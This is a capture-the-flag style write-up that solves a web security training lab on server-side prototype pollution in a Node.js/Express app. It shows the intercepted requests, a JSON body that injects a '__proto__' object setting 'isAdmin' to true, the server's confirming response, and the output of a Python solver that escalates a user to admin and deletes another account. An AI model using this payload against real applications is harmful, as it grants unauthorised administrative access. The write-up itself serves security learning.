# Lab: Privilege escalation via server-side prototype pollution

### Instructions

This lab is built on Node.js and the Express framework. It is vulnerable to server-side prototype pollution because it unsafely merges user-controllable input into a server-side JavaScript object. This is simple to detect because any polluted properties inherited via the prototype chain are visible in an HTTP response.

To solve the lab:

1. Find a prototype pollution source that you can use to add arbitrary properties to the global Object.prototype.
2. Identify a gadget property that you can use to escalate your privileges.
3. Access the admin panel and delete the user carlos.

You can log in to your own account with the following credentials: `wiener:peter`

Note:

When testing for server-side prototype pollution, it's possible to break application functionality or even bring down the server completely. If this happens to your lab, you can manually restart the server using the button provided in the lab banner. Remember that you're unlikely to have this option when testing real websites, so you should always use caution.


### Solution

Logging into the app and intercepting the change address feature in Burp we see:

```
POST /my-account/change-address HTTP/2
Host: 0ae40015044b5af28101a39600ee0044.web-security-academy.net
Cookie: session=mFIie03SjWHrYmJlWoFli5i86oul9ffM
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/json;charset=UTF-8
Content-Length: 168
Origin: https://0ae40015044b5af28101a39600ee0044.web-security-academy.net
Referer: https://0ae40015044b5af28101a39600ee0044.web-security-academy.net/my-account?id=wiener
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"mFIie03SjWHrYmJlWoFli5i86oul9ffM"}
```

Looking in devtools we see on this page a JS file called `updateAddress.js` which contains an `isAdmin` check:

```js
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4) {
            const responseJson = JSON.parse(this.responseText);
            const form = document.querySelector('form[name="change-address-form"');
            const formParent = form.parentElement;
            form.remove();
            const div = document.createElement("div");
            if (this.status == 200) {
                const header = document.createElement("h3");
                header.textContent = 'Updated Billing and Delivery Address';
                div.appendChild(header);
                formParent.appendChild(div);
                for (const [key, value] of Object.entries(responseJson).filter(e => e[0] !== 'isAdmin')) {
                    const label = document.createElement("label");
                    label.textContent = `${toLabel(key)}`;
                    div.appendChild(label);
                    const p = document.createElement("p");
                    p.textContent = `${JSON.stringify(value).replaceAll("\"", "")}`;
                    div.appendChild(p);
```

This is confirmed as when the change address request is sent we see:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener","address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":false}
```

Let's update the change address request to:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"VwtO4u4lI5hTIvgxNd0PMJLlua8RDMSG",
"__proto__": {
    "isAdmin":true
}}
```

(don't forget the comma after the `sessionId` field like I originally did or you'll get a parsing error)

And we can confirm the pollution worked in the response:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener","address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":true}
```

Now, refreshing the page we see and admin panel button. We can use this to delete carlos and solve the lab:

```
Users
wiener - Delete
carlos - Delete
```

### Python Solution

See `proto_06.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_06_privilege_escalation_via_server-side_prototype_pollution]
└─$ python proto_06.py https://0a3200bc04c198f8848f8bfa00c900a8.web-security-academy.net/
[+] Logged in as wiener
Status code: 200
[+] SessionID is: eFibFxNvigQcEGW1IxKxDBQqEmp9r3Na
[*] Performing prototype pollution to escalate to admin
[+] Deleted Carlos... Lab solved
```